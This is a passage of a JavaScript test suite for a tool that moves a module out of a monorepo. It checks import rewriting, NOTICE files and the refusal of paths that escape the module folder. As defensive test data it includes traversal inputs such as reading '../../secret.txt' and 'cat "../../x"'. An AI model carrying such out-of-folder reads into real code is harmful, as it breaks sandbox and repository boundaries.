  refusal(() => moveModule(options(fixture, makeTemplate(), target, { ref: 'HEAD' }), quiet), /modules\/foo\/link\.txt is a link or special file/);
  assert.ok(!fs.existsSync(target));
});

test('a regular expression after a keyword is read as one, so a quote in it does not hide the next import', () => {
  const file = { file: 'modules/foo/a.ts', moduleDir: 'modules/foo' };
  for (const keyword of ['return', 'typeof', 'case', 'in', 'of', 'void', 'delete', 'throw', 'new', 'else', 'do', 'yield', 'await']) {
    const source = `const f = (s) => { ${keyword} /'/.test(s) || require('module-kit'); };\n`;
    assert.equal(rewriteSource(source, file), `const f = (s) => { ${keyword} /'/.test(s) || require('@listen-fire/module-kit'); };\n`, keyword);
  }
  // A division after a name or a number stays a division.
  assert.equal(rewriteSource("const q = a / b / 2; const s = 'x'; require('module-kit');\n", file), "const q = a / b / 2; const s = 'x'; require('@listen-fire/module-kit');\n");
  // A word that merely ends like a keyword is a name.
  assert.equal(rewriteSource("const q = xreturn / 2; const s = 'a'; require('module-kit');\n", file), "const q = xreturn / 2; const s = 'a'; require('@listen-fire/module-kit');\n");
});

test('a workspace range in peerDependencies is rewritten like a dependency; any other range is kept as written', () => {
  const { pkg } = rewrite({
    ...MODULE_PACKAGE,
    peerDependencies: { '@listen-fire/engine': 'workspace:^', '@listen-fire/module-kit': 'workspace:~', zod: '>=4 <5' },
  });
  assert.deepEqual(pkg.peerDependencies, { '@listen-fire/engine': '^0.18.0', '@listen-fire/module-kit': '~0.17.0', zod: '>=4 <5' });
  refusal(() => rewrite({ ...MODULE_PACKAGE, peerDependencies: { '@listen-fire/nope': 'workspace:^' } }), /peerDependencies\.@listen-fire\/nope .*no package named/);
});

test('--author names the one commit\'s author and committer, writes no git config, and the closing line says who it is by', () => {
  const fixture = makeMainCheckout();
  const template = makeTemplate();
  const target = path.join(scratch(), 'out');
  const said = [];
  moveModule(options(fixture, template, target, { author: 'Made Up Person <made.up@example.invalid>' }), (line) => said.push(line));
  assert.equal(git(target, 'log', '-1', '--format=%an <%ae>|%cn <%ce>').trim(), 'Made Up Person <made.up@example.invalid>|Made Up Person <made.up@example.invalid>');
  assert.throws(() => git(target, 'config', '--local', 'user.name'));
  assert.ok(said.at(-1).includes('Made Up Person <made.up@example.invalid>') && /--author/.test(said.at(-1)), said.at(-1));

  const plain = path.join(scratch(), 'plain');
  const saidPlain = [];
  moveModule(options(fixture, template, plain), (line) => saidPlain.push(line));
  assert.ok(saidPlain.at(-1).includes('Test <test@example.com>') && /git settings/.test(saidPlain.at(-1)), saidPlain.at(-1));
});

test('an --author that is not "Name <address>" is refused', () => {
  const fixture = makeMainCheckout();
  const target = path.join(scratch(), 'o');
  for (const author of ['Just A Name', '<only@example.invalid>', 'Name <a b>']) {
    refusal(() => moveModule(options(fixture, makeTemplate(), target, { author }), quiet), /--author .* "Name <address>"/);
  }
  assert.ok(!fs.existsSync(target));
});

// ---- a path that leaves the module's folder, in every form ------------------

const inTest = { file: 'modules/foo/__test__/a.unit.test.ts', moduleDir: 'modules/foo' };
const inRoot = { file: 'modules/foo/a.ts', moduleDir: 'modules/foo' };
const leaves = /modules\/foo\/.* line \d+ .*which leaves the module's folder.*(inside the module|LEAVING_REWRITES)/s;

test('path.join and path.resolve from __dirname are counted by depth', () => {
  for (const call of ["path.join(__dirname, '..', 'fixtures')", "join(__dirname, '..', 'fixtures', 'x.json')", "path.resolve(__dirname, './sub', '..', 'fixtures')", "path.join(__dirname, '../fixtures')"]) {
    const source = `const p = ${call};\n`;
    assert.equal(rewriteSource(source, inTest), source, call);
  }
  refusal(() => rewriteSource("\nconst p = path.join(__dirname, '..', '..', 'other');\n", inTest), /modules\/foo\/__test__\/a\.unit\.test\.ts line 2 .*'\.\.'.*leaves the module's folder/s);
  refusal(() => rewriteSource("const p = path.resolve(__dirname, '..', '..', '..', 'packages', 'module-kit');\n", inTest), leaves);
  refusal(() => rewriteSource("const p = join(__dirname, '..', '..');\n", inTest), leaves);
  refusal(() => rewriteSource("const p = path.join(__dirname, '..', 'x');\n", inRoot), leaves);
  refusal(() => rewriteSource("const p = path.join(import.meta.dirname, '..', '..', 'x');\n", inTest), leaves);
  refusal(() => rewriteSource("const p = path.join(process.cwd(), '..', 'x');\n", inRoot), leaves);
  assert.equal(rewriteSource("const p = path.join(process.cwd(), 'x', '..', 'y');\n", inRoot), "const p = path.join(process.cwd(), 'x', '..', 'y');\n");
});

test('a plain string that begins ../ and resolves above the folder is refused, whatever call it is passed to', () => {
  refusal(() => rewriteSource("const where = ['../../docs/x.md'];\n", inRoot), leaves);
  refusal(() => rewriteSource("fs.readFileSync(`../../docs/x.md`);\n", inRoot), leaves);
  refusal(() => rewriteSource("\n\nconst a = { file: \"../../../x\" };\n", inTest), /line 3 .*'\.\.\/\.\.\/\.\.\/x'/);
  // Inside the folder from the file it is in: kept. Text that merely contains ../ is not a path that begins with it.
  for (const source of ["const a = '../fixtures/x.json';\n", "const a = 'see ../../docs';\n", "const a = `${x}/../../y`;\n", "// '../../docs/x.md'\n"]) {
    assert.equal(rewriteSource(source, inTest), source);
  }
  refusal(() => rewriteSource("const a = '../../docs/x.md';\n", { file: 'modules/foo/a.ts', moduleDir: 'modules/foo' }), leaves);
});

test('vi.mock, vi.importActual and a backtick specifier are specifiers: rewritten by the map, refused when they leave', () => {
  const source = "vi.mock('module-kit/log');\nconst a = await vi.importActual('module-kit/x');\nvi.doMock(\"engine-contracts\");\nconst b = await import(`module-kit/lazy`);\nconst c = require(`${x}/module-kit`);\n";
  assert.equal(
    rewriteSource(source, inRoot),
    "vi.mock('@listen-fire/module-kit/log');\nconst a = await vi.importActual('@listen-fire/module-kit/x');\nvi.doMock(\"@listen-fire/engine-contracts\");\nconst b = await import(`@listen-fire/module-kit/lazy`);\nconst c = require(`${x}/module-kit`);\n",
  );
  refusal(() => rewriteSource("vi.mock('../../other/thing');\n", inRoot), leaves);
  refusal(() => rewriteSource("const b = await import(`../../other`);\n", inRoot), leaves);
  refusal(() => rewriteSource("vi.mock('movement-engine/private/y');\n", inRoot), /'movement-engine\/private\/y'/);
});

test('a triple slash reference is rewritten by the map where a rule exists and refused where it leaves the folder', () => {
  const head = '// header\n';
  assert.equal(rewriteSource(`${head}/// <reference types="module-kit" />\n/// <reference path="./local.d.ts" />\nexport {};\n`, inRoot), `${head}/// <reference types="@listen-fire/module-kit" />\n/// <reference path="./local.d.ts" />\nexport {};\n`);
  refusal(() => rewriteSource(`${head}/// <reference path="../../types/x.d.ts" />\nexport {};\n`, inRoot), /modules\/foo\/a\.ts line 2 .*'\.\.\/\.\.\/types\/x\.d\.ts'.*leaves the module's folder/s);
  refusal(() => rewriteSource("/// <reference types='movement-engine/private/y' />\n", inRoot), /line 1 .*'movement-engine\/private\/y'/);
  const later = "export {};\n/// <reference path='../../types/x.d.ts' />\n";
  // Past the first line of code it is a comment like any other, but its text is still a string in no code: kept.
  assert.equal(rewriteSource(later, inRoot), later);
});

test('the scripts of the module\'s package.json may not name a path above the folder', () => {
  const text = `{\n  "scripts": {\n    "test": "jest --config jest.config.cjs",\n    "lint": "eslint ../../shared/eslintrc.cjs src",\n    "bench": "tsx ../../bench/run.ts"\n  }\n}\n`;
  const pkg = JSON.parse(text);
  const where = { moduleDir: 'modules/foo', file: 'modules/foo/package.json', text };
  refusal(() => refuseScriptsThatLeave(pkg, where), /modules\/foo\/package\.json line 4: scripts\.lint .*'\.\.\/\.\.\/shared\/eslintrc\.cjs'.*leaves the module's folder/s);
  // A script the move drops or replaces is not carried over, so what it names does not matter.
  refuseScriptsThatLeave({ scripts: { bench: 'tsx ../../bench/run.ts', 'code:type-check': 'tsc && node ../../scripts/check-module-boundary.cjs', test: 'jest --config ../../jest.config.base.cjs' } }, { moduleDir: 'modules/foo', file: 'modules/foo/package.json', text: '' });
  // The family of a dropped script goes with it (`bench:sheets`), and a name that only starts with the same letters does not.
  refuseScriptsThatLeave({ scripts: { 'bench:sheets': 'node ../../nope.cjs' } }, { moduleDir: 'modules/foo', file: 'modules/foo/package.json', text: '' });
  refusal(() => refuseScriptsThatLeave({ scripts: { benchmark: 'node ../../nope.cjs' } }, { moduleDir: 'modules/foo', file: 'modules/foo/package.json', text: '' }), /scripts\.benchmark/);
  refusal(() => refuseScriptsThatLeave({ scripts: { prebuild: 'node ../../nope.cjs' } }, { moduleDir: 'modules/foo', file: 'modules/foo/package.json', text: '' }), /scripts\.prebuild/);
  // Through the whole move: nothing is written.
  const fixture = makeMainCheckout();
  const withScript = { ...MODULE_PACKAGE, scripts: { ...MODULE_PACKAGE.scripts, lint: 'eslint ../../shared/x.cjs' } };
  put(fixture.main, 'modules/foo/package.json', `${JSON.stringify(withScript, null, 2)}\n`);
  git(fixture.main, 'add', 'modules/foo/package.json');
  git(fixture.main, 'commit', '--quiet', '-m', 'lint');
  const target = path.join(scratch(), 'out');
  refusal(() => moveModule(options(fixture, makeTemplate(), target, { ref: 'HEAD' }), quiet), /scripts\.lint/);
  assert.ok(!fs.existsSync(target));
});

test('a test seen through the real move: a path that leaves in any form stops the move with its file and line', () => {
  const fixture = makeMainCheckout();
  put(fixture.main, 'modules/foo/__test__/paths.ts', "export {};\nexport const p = path.join(__dirname, '..', '..', '..', 'packages');\n");
  git(fixture.main, 'add', 'modules/foo/__test__/paths.ts');
  git(fixture.main, 'commit', '--quiet', '-m', 'paths');
  const target = path.join(scratch(), 'out');
  refusal(() => moveModule(options(fixture, makeTemplate(), target, { ref: 'HEAD' }), quiet), /modules\/foo\/__test__\/paths\.ts line 2 /);
  assert.ok(!fs.existsSync(target));
});

// The workflow lives in the template repository, not beside this script.
test('the template\'s check.yml names no module', { skip: !process.env.LF_MODULE_TEMPLATE && 'LF_MODULE_TEMPLATE names no template repository' }, () => {
  assert.ok(!/only module/i.test(fs.readFileSync(path.join(process.env.LF_MODULE_TEMPLATE, '.github/workflows/check.yml'), 'utf8')));
});

// ---- the second pass: a plain pattern over the result, no scanner -------------

const result = (files) => new Map(Object.entries(files).map(([file, text]) => [file, Buffer.from(text)]));
const second = (files, allow = []) => () => checkResult(result(files), { moduleDir: 'modules/foo', allow });

test('second pass: a quoted internal package name left in a file is refused, with file, line and text', () => {
  refusal(second({ 'modules/foo/a.ts': "export {};\nconst x = require('module-kit');\n" }), /modules\/foo\/a\.ts line 2: .*'module-kit'.*this still names the main repository's package module-kit\. Either the script missed an import here \(a fault in the script: report it\) or this is text that only looks like one \(then add the file and line to the allow list at the top of the script\)\./s);
});

test('second pass: a name followed by a slash is refused, in any quote', () => {
  refusal(second({ 'modules/foo/a.ts': 'const x = "movement-engine/public/adapter";\n' }), /a\.ts line 1: .*movement-engine\/public\/adapter/s);
});

test('second pass: the names check reads code files only, not prose', () => {
  assert.doesNotThrow(second({ 'modules/foo/notes.md': "see 'engine-contracts/plugin_spec'\n", 'modules/foo/CHANGELOG.md': 'uses `module-kit` and "handbook/x"\n', 'modules/foo/data.json': '{"a":"module-kit"}\n' }));
});

test('second pass: every code extension is read by the names check', () => {
  for (const ext of SOURCE_EXTENSIONS) {
    refusal(second({ [`modules/foo/a${ext}`]: "x('module-kit');\n" }), /line 1:/);
  }
});

test('second pass: a line wholly a comment is skipped, whatever opens it', () => {
  assert.doesNotThrow(second({ 'modules/foo/a.ts': "// uses 'module-kit' here\n   // and \"handbook/x\"\n/* 'module-kit' */\n/*\n * 'module-kit' in a block\n */\n" }));
});

test('second pass: a line that starts like a comment but holds code is read', () => {
  refusal(second({ 'modules/foo/a.ts': "/* x */ import k from 'module-kit';\n" }), /a\.ts line 1: .*'module-kit'/s);
});

test('second pass: a star line after code is read, and one inside a block comment is not', () => {
  refusal(second({ 'modules/foo/a.ts': "const a = 2\n  * require('module-kit');\n" }), /a\.ts line 2: .*'module-kit'/s);
  assert.doesNotThrow(second({ 'modules/foo/a.ts': "/*\n * see 'module-kit'\n * and 'handbook/x'\n */\n" }));
});

test('second pass: text after the closing of a block comment on its line is read', () => {
  refusal(second({ 'modules/foo/a.ts': "/*\n * x\n */ import k from 'module-kit';\n" }), /a\.ts line 3: .*'module-kit'/s);
});

test('second pass: a name written as a pattern is a hit, and a published name is not', () => {
  refusal(second({ 'modules/foo/a.ts': "const m = { '^module-kit$': 'x' };\n" }), /a\.ts line 1: .*module-kit/s);
  refusal(second({ 'modules/foo/a.ts': "const m = { '^module-kit/(.*)$': 'x' };\n" }), /a\.ts line 1: .*module-kit/s);
  assert.doesNotThrow(second({ 'modules/foo/a.ts': "const m = { '^@listen-fire/module-kit$': 'x', '^module-kit-extra$': 'y' };\n" }));
});

test('second pass: a name in a comment at the end of a line of code is still a hit, and the refusal says so', () => {
  refusal(second({ 'modules/foo/a.ts': "const a = 1; // was 'module-kit'\n" }), /a\.ts line 1: .*'module-kit'.*A name in a comment at the end of a line of code counts too/s);
});

test('second pass: a backtick string that is the whole argument of a call is a hit', () => {
  refusal(second({ 'modules/foo/a.ts': 'const x = require(`module-kit/adapter`);\n' }), /a\.ts line 1: .*module-kit\/adapter/s);
});

test('second pass: a backtick string that is the whole right side of from is a hit', () => {
  refusal(second({ 'modules/foo/a.ts': 'import a from `handbook/testing`;\n' }), /a\.ts line 1: .*handbook\/testing/s);
});

test('second pass: a backtick name in the middle of a line is not a hit', () => {
  assert.doesNotThrow(second({ 'modules/foo/a.ts': 'const s = 1; x = foo + `module-kit` + 2;\nconst t = `see ${a} and module-kit`;\nconst u = `module-kit${a}`;\n' }));
});

test('second pass: a published name does not trip it', () => {
  assert.doesNotThrow(second({ 'modules/foo/a.ts': "import a from '@listen-fire/module-kit';\nimport b from \"@listen-fire/engine/public/adapter\";\nimport c from `@listen-fire/handbook/x`;\n" }));
});

test('second pass: an ordinary sentence with the word handbook does not trip it', () => {
  assert.doesNotThrow(second({ 'modules/foo/README.md': "Read the handbook, then the module-kit docs.\nconst s = 'the handbook says so';\n" }));
});

test('second pass: a name that only starts like an internal one does not trip it', () => {
  assert.doesNotThrow(second({ 'modules/foo/a.ts': "const a = 'module-kits'; const b = 'handbooks/x'; const c = 'my-module-kit';\n" }));
});

test('second pass: a file and line on the allow list are let through, and only those', () => {
  const files = { 'modules/foo/a.ts': "const x = 'module-kit';\nconst y = 'module-kit';\n" };
  refusal(second(files, [{ file: 'modules/foo/a.ts', line: 1 }]), /a\.ts line 2:/);
  assert.doesNotThrow(second(files, [{ file: 'modules/foo/a.ts', line: 1 }, { file: 'modules/foo/a.ts', line: 2 }]));
});

test('second pass: every hit is named in one refusal', () => {
  refusal(second({ 'modules/foo/a.ts': "x('module-kit');\ny('handbook/z');\n" }), /line 1:.*line 2:/s);
});

test('second pass: the allow list is empty today', () => {
  assert.deepEqual(ALLOWED_TEXT, []);
});

test('second pass: a file outside the module folder is not read', () => {
  assert.doesNotThrow(second({ 'scripts/x.mjs': "'module-kit'\n" }));
});

test('second pass: a quoted .. in a code file that resolves above the folder is refused', () => {
  refusal(second({ 'modules/foo/a.ts': "const x = require('..');\n" }), /a\.ts line 1: .*'\.\.'.*leaves the module's folder \(it is modules from the repository root\)/s);
});

test('second pass: ../ and ./../ forms above the folder are refused, in any quote', () => {
  refusal(second({ 'modules/foo/a.ts': 'x("../../shared/y");\n' }), /a\.ts line 1: .*\.\.\/\.\.\/shared\/y/s);
  refusal(second({ 'modules/foo/a.ts': 'x(`./../z`);\n' }), /a\.ts line 1: .*\.\/\.\.\/z/s);
  refusal(second({ 'modules/foo/__test__/a.mjs': "x('../../../packages');\n" }), /a\.mjs line 1: .*\.\.\/\.\.\/\.\.\/packages/s);
});

test('second pass: the path message says what to do for test data', () => {
  refusal(second({ 'modules/foo/a.ts': "x('../../shared/y');\n" }), /if this is test data and not a path, add the file and line to the allow list/);
});

test('second pass: a .. that stays inside the folder is let through', () => {
  assert.doesNotThrow(second({ 'modules/foo/__test__/a.ts': "x('../adapter'); y('./../index');\n" }));
});

test('second pass: a path to a file the new repository has at its root is let through', () => {
  assert.doesNotThrow(second({ 'modules/foo/jest.config.cjs': "require('../../jest.config.base.cjs');\n" }));
});

test('second pass: the path pattern reads code files only for code strings', () => {
  assert.doesNotThrow(second({ 'modules/foo/notes.md': "see '../../elsewhere'\n" }));
});

test('second pass: the path fields of package.json are read', () => {
  const pkg = (fields) => ({ 'modules/foo/package.json': `${JSON.stringify(fields, null, 2)}\n` });
  refusal(second(pkg({ main: '../../x.js' })), /package\.json line 2: .*'\.\.\/\.\.\/x\.js'/s);
  refusal(second(pkg({ types: '../t.d.ts' })), /package\.json line 2: .*'\.\.\/t\.d\.ts'/s);
  refusal(second(pkg({ lf: { component: '../../dist/x.wasm' } })), /package\.json line 3: .*'\.\.\/\.\.\/dist\/x\.wasm'/s);
  refusal(second(pkg({ lf: { kit: { fake: ['node', '../../fake.cjs'] } } })), /package\.json line 6: .*'\.\.\/\.\.\/fake\.cjs'/s);
  refusal(second(pkg({ exports: { '.': { import: '../x.mjs' } } })), /package\.json line 4: .*'\.\.\/x\.mjs'/s);
  refusal(second(pkg({ bin: { tool: '../../bin/tool.js' } })), /package\.json line 3: .*'\.\.\/\.\.\/bin\/tool\.js'/s);
  refusal(second(pkg({ scripts: { lint: 'eslint ../../shared/x.cjs src' } })), /package\.json line 3: .*'\.\.\/\.\.\/shared\/x\.cjs'/s);
});

test('second pass: package.json fields that stay inside the folder or name a root file are let through', () => {
  const text = JSON.stringify({ main: './dist/a.js', lf: { component: 'dist/a.wasm', kit: { fake: ['node', '__test__/s.cjs'] } }, scripts: { 'build:npm': 'node ../../scripts/build-npm-package.mjs .' } }, null, 2);
  assert.doesNotThrow(second({ 'modules/foo/package.json': text }));
});

test('second pass: .json, .mvt and .sh files are read for a quoted path', () => {
  refusal(second({ 'modules/foo/tsconfig.json': '{ "extends": "../../tsconfig.base.json" }\n' }), /tsconfig\.json line 1: .*'\.\.\/\.\.\/tsconfig\.base\.json'/s);
  refusal(second({ 'modules/foo/kit-writes/a.mvt': 'read "../../secret.txt"\n' }), /a\.mvt line 1: .*secret\.txt/s);
  refusal(second({ 'modules/foo/run.sh': 'cat "../../x"\n' }), /run\.sh line 1: .*'\.\.\/\.\.\/x'/s);
});

test('second pass: a shell file is read for an unquoted path too', () => {
  refusal(second({ 'modules/foo/run.sh': '#!/bin/sh\ncd ../..\n' }), /run\.sh line 2: .*'\.\.\/\.\.'/s);
});

test('second pass: a path hit on the allow list is let through', () => {
  assert.doesNotThrow(second({ 'modules/foo/a.ts': "x('../../shared/y');\n" }, [{ file: 'modules/foo/a.ts', line: 1 }]));
});

// ---- the scanner's known faults ---------------------------------------------

const scan = (source) => rewriteSource(source, { file: 'modules/foo/a.ts', moduleDir: 'modules/foo' });

test('a keyword after a dot is a plain name, so a slash after it is a division', () => {
  assert.equal(scan("const a = o.of / 2; const k = require('module-kit');\n"), "const a = o.of / 2; const k = require('@listen-fire/module-kit');\n");
});

test('a keyword after ?. is a plain name too', () => {
  assert.equal(scan("const a = o?.in / 2; const s = 'x'; require('module-kit');\n"), "const a = o?.in / 2; const s = 'x'; require('@listen-fire/module-kit');\n");
});

test('every keyword after a dot is a plain name', () => {
  for (const word of KEYWORDS_BEFORE_A_REGEX) {
    assert.equal(scan(`const a = o.${word} / 2; const s = 'x'; require('module-kit');\n`), `const a = o.${word} / 2; const s = 'x'; require('@listen-fire/module-kit');\n`, word);
  }
});

test('a slash after => starts a regular expression', () => {
  assert.equal(scan("const f = (s) => /'/.test(s); require('module-kit');\n"), "const f = (s) => /'/.test(s); require('@listen-fire/module-kit');\n");
});

test('a slash after an operator starts a regular expression', () => {
  for (const operator of ['+', '-', '*', '%', '<', '>', '~', '^']) {
    assert.equal(scan(`const f = (s) => 1 ${operator} /'/.test(s); require('module-kit');\n`), `const f = (s) => 1 ${operator} /'/.test(s); require('@listen-fire/module-kit');\n`, operator);
  }
});

test('a slash after ++ or -- is a division', () => {
  assert.equal(scan("let a = 1; a++ / 2 + 'x'; require('module-kit');\n"), "let a = 1; a++ / 2 + 'x'; require('@listen-fire/module-kit');\n");
  assert.equal(scan("let a = 1; a-- / 2 + 'x'; require('module-kit');\n"), "let a = 1; a-- / 2 + 'x'; require('@listen-fire/module-kit');\n");
});

test('a division after a closing bracket stays a division', () => {
  assert.equal(scan("const a = (1) / 2 + 'x'; const b = [1][0] / 2 + 'y'; require('module-kit');\n"), "const a = (1) / 2 + 'x'; const b = [1][0] / 2 + 'y'; require('@listen-fire/module-kit');\n");
});

test('a bare .. specifier is judged by the leaving rule', () => {
  refusal(() => scan("const up = require('..');\n"), /modules\/foo\/a\.ts line 1 .*'\.\.'.*leaves the module's folder/s);
});

test('a bare ../.. specifier and a ./../x specifier are judged by the leaving rule', () => {
  refusal(() => scan("import x from '../..';\n"), /line 1 .*'\.\.\/\.\.'.*leaves the module's folder/s);
  refusal(() => scan("import x from './../x';\n"), /line 1 .*'\.\/\.\.\/x'.*leaves the module's folder/s);
});

test('a bare .. string that is not a specifier is not judged by the first pass', () => {
  assert.equal(scan("const isUp = segment === '..';\n"), "const isUp = segment === '..';\n");
});

// ---- the second pass alone, through the real move -----------------------------

test('with the scanner\'s rewrite off, the second pass alone stops the move, names file and line, and writes nothing', () => {
  const fixture = makeMainCheckout();
  const target = path.join(scratch(), 'out');
  refusal(() => moveModule(options(fixture, makeTemplate(), target, { ref: 'HEAD', skipImportRewrite: true }), quiet), /modules\/foo\/adapter\.ts line 1: .*'module-kit\/adapter\/base'.*this still names the main repository's package module-kit/s);
  assert.ok(!fs.existsSync(target));
});

test('with the scanner\'s rewrite on, the same move passes the second check', () => {
  const fixture = makeMainCheckout();
  const target = path.join(scratch(), 'out');
  assert.doesNotThrow(() => moveModule(options(fixture, makeTemplate(), target, { ref: 'HEAD' }), quiet));
});

// ---- NOTICE ------------------------------------------------------------------

const LICENSES = {
  MIT: [
    { name: 'zod', versions: ['4.6.7'] },
    { name: '@scope/a', versions: ['1.0.0', '2.0.0'] },
  ],
  'Apache-2.0': [{ name: 'tslib', versions: ['2.8.1'] }],
};

test('NOTICE lists each bundled package once per version, sorted by name, with its licence', () => {
  const text = noticeText(LICENSES);
  assert.ok(text.startsWith('Listen-Fire\nCopyright 2026 Azava Limited\n'));
  const lines = text.split('\n').filter((line) => /^\S+ \d+\.\d+\.\d+ \S+$/.test(line));
  assert.deepEqual(lines, ['@scope/a 1.0.0 MIT', '@scope/a 2.0.0 MIT', 'tslib 2.8.1 Apache-2.0', 'zod 4.6.7 MIT']);
  assert.ok(text.endsWith('\n') && !text.endsWith('\n\n'));
});

test('NOTICE is the same text for the same packages whatever order pnpm lists them in', () => {
  const reversed = Object.fromEntries(Object.entries(LICENSES).reverse().map(([licence, packages]) => [licence, [...packages].reverse()]));
  assert.equal(noticeText(reversed), noticeText(LICENSES));
});

test('NOTICE with no bundled package says so', () => {
  assert.ok(noticeText({}).includes('This module bundles no third-party package.'));
});

test('NOTICE of a Rust module: the crates its normal dependencies reach, a proc macro\'s included, development and build dependencies and the crate itself left out; one with no licence is UNKNOWN, by name', () => {
  const normal = [{ kind: null, target: null }];
  const metadata = {
    packages: [
      { id: 'root', name: 'lf-limiter', version: '0.1.0', license: 'Apache-2.0' },
      { id: 'a', name: 'tokio', version: '1.0.0', license: 'MIT' },
      { id: 'b', name: 'bytes', version: '1.1.0', license: 'MIT' },
      { id: 'm', name: 'macro', version: '0.1.0', license: 'MIT OR Apache-2.0' },
      { id: 'n', name: 'nolicence', version: '2.0.0', license: null, license_file: 'LICENSE.txt' },
      { id: 'd', name: 'dev-only', version: '3.0.0', license: 'MIT' },
      { id: 'c', name: 'cc', version: '1.2.0', license: 'MIT' },
    ],
    resolve: {
      root: 'root',
      nodes: [
        { id: 'root', deps: [{ pkg: 'a', dep_kinds: normal }, { pkg: 'm', dep_kinds: normal }, { pkg: 'd', dep_kinds: [{ kind: 'dev', target: null }] }] },
        { id: 'a', deps: [{ pkg: 'b', dep_kinds: normal }, { pkg: 'c', dep_kinds: [{ kind: 'build', target: null }] }] },
        { id: 'm', deps: [{ pkg: 'n', dep_kinds: [{ kind: 'build', target: null }, { kind: null, target: null }] }, { pkg: 'a', dep_kinds: normal }] },
        { id: 'b', deps: [] }, { id: 'n', deps: [] }, { id: 'd', deps: [] }, { id: 'c', deps: [] },
      ],
    },
  };
  const crates = cratesOf(metadata);
  assert.deepEqual(crates, { MIT: [{ name: 'tokio', versions: ['1.0.0'] }, { name: 'bytes', versions: ['1.1.0'] }], 'MIT OR Apache-2.0': [{ name: 'macro', versions: ['0.1.0'] }], UNKNOWN: [{ name: 'nolicence', versions: ['2.0.0'] }] });
  const text = noticeText(crates, { from: 'cargo' });
  assert.match(text, /The Rust crates this module's component is built from, as cargo metadata resolves\nCargo\.lock for wasm32-wasip2/);
  assert.match(text, /\nnolicence 2\.0\.0 UNKNOWN\n/);
  assert.doesNotMatch(text, /component\.ts/);
});

// ---- a module that fills a host role (role-modules/<name>) -------------------

const ROLE_PACKAGE = {
  name: '@lf/rolly-module',
  private: true,
  version: '0.1.0',
  license: 'Apache-2.0',
  scripts: { 'code:type-check': 'tsc --pretty --noEmit', test: 'jest --config jest.config.cjs', 'build:component': 'lf-build-component' },
  lf: { name: '@lf/rolly', role: 'models', component: 'dist/rolly.wasm', reaches: ['api.rolly.example'] },
  dependencies: { zod: '4.6.7' },
  devDependencies: {
    '@listen-fire/module-kit': 'workspace:^',
    '@listen-fire/module-runtime': 'workspace:^',
    'module-runtime': 'workspace:@listen-fire/module-runtime@*',
  },
};

function makeRoleCheckout() {
  const fixture = makeMainCheckout();
  put(fixture.main, 'packages/module-runtime/package.json', JSON.stringify({ name: '@listen-fire/module-runtime', version: '0.12.9' }));
  put(fixture.main, 'role-modules/rolly/package.json', `${JSON.stringify(ROLE_PACKAGE, null, 2)}\n`);
  put(fixture.main, 'role-modules/rolly/component.ts', "import { slotAnswer } from 'module-runtime/module_wire/slot_answer';\nexport const a = slotAnswer;\n");
  put(fixture.main, 'role-modules/rolly/tsconfig.json', '{"own": true}\n');
  put(fixture.main, 'role-modules/rolly/jest.config.cjs', "// its own: it reads prompts as text\nmodule.exports = require('../../jest.config.base.cjs')(__dirname);\n");
  put(fixture.main, 'role-modules/rolly/LICENSE', 'licence\n');
  put(fixture.main, 'role-modules/rolly/CHANGELOG.md', '# rolly\n');
  git(fixture.main, 'add', '.');
  git(fixture.main, 'commit', '--quiet', '-m', 'a role module');
  return { ...fixture, head: git(fixture.main, 'rev-parse', 'HEAD').trim() };
}

test('a module under role-modules/ lands at modules/<name>, and is not given what only an npm package has', () => {
  const fixture = makeRoleCheckout();
  const target = path.join(scratch(), 'rolly');
  moveModule({ module: 'rolly', from: fixture.main, ref: fixture.head, target, template: makeTemplate(), 'publish-to': 'ghcr.io/x/rolly', release: '0.18.0' }, quiet);
  const files = filesOf(target);
  assert.ok(files.includes('modules/rolly/component.ts') && files.includes('modules/rolly/LICENSE') && files.includes('modules/rolly/CHANGELOG.md'));
  assert.ok(!files.some((file) => file.startsWith('role-modules/')));
  assert.ok(!files.includes('modules/rolly/tsconfig.build.json'), 'a private module has no npm build settings');
  assert.equal(fs.readFileSync(path.join(target, 'modules/rolly/tsconfig.json'), 'utf8'), '{"own": true}\n');
  assert.match(fs.readFileSync(path.join(target, 'modules/rolly/jest.config.cjs'), 'utf8'), /its own/);
  const pkg = JSON.parse(fs.readFileSync(path.join(target, 'modules/rolly/package.json'), 'utf8'));
  assert.equal(pkg.private, true);
  assert.ok(!('publishConfig' in pkg) && !('build:npm' in pkg.scripts));
  assert.deepEqual(pkg.repository, { type: 'git', url: 'https://github.com/listen-fire/rolly.git', directory: 'modules/rolly' });
  assert.equal(pkg.devDependencies['@listen-fire/module-runtime'], '^0.12.9');
  assert.ok(!('module-runtime' in pkg.devDependencies), 'the alias dependency is deleted');
  assert.match(fs.readFileSync(path.join(target, 'modules/rolly/component.ts'), 'utf8'), /from '@listen-fire\/module-runtime\/module_wire\/slot_answer'/);
  const readme = fs.readFileSync(path.join(target, 'README.md'), 'utf8');
  assert.match(readme, /listen-fire add models=@lf\/rolly/);
  assert.ok(!/npm package|\{\{/.test(readme));
  const contributing = fs.readFileSync(path.join(target, 'CONTRIBUTING.md'), 'utf8');
  assert.match(contributing, /is not an npm package/);
  assert.ok(!/tsconfig\.build\.json|\{\{/.test(contributing));
});

test('a Rust module keeps its own scripts, and a quoted path out of its folder in Rust source is refused', () => {
  const fixture = makeRoleCheckout();
  const rust = { name: '@lf/rusty-module', private: true, version: '0.1.0', scripts: { 'build:component': 'node build.mjs' }, lf: { name: '@lf/rusty', role: 'limiter', component: 'dist/rusty.wasm', reaches: [] } };
  put(fixture.main, 'role-modules/rusty/package.json', `${JSON.stringify(rust, null, 2)}\n`);
  put(fixture.main, 'role-modules/rusty/Cargo.toml', '[package]\nname = "rusty"\n');
  put(fixture.main, 'role-modules/rusty/src/lib.rs', 'pub const A: &str = "fine";\n');
  git(fixture.main, 'add', '.');
  git(fixture.main, 'commit', '--quiet', '-m', 'a rust module');
  const ref = git(fixture.main, 'rev-parse', 'HEAD').trim();
  const target = path.join(scratch(), 'rusty');
  moveModule({ module: 'rusty', from: fixture.main, ref, target, template: makeTemplate({ checkWorkflow: CHECK_WITH_FOLDER }) }, quiet);
  const pkg = JSON.parse(fs.readFileSync(path.join(target, 'modules/rusty/package.json'), 'utf8'));
  assert.deepEqual(Object.keys(pkg.scripts), ['build:component']);
  put(fixture.main, 'role-modules/rusty/src/lib.rs', 'const T: &str = include_str!("../../../packages/x/table.json");\n');
  git(fixture.main, 'add', '.');
  git(fixture.main, 'commit', '--quiet', '-m', 'leaks');
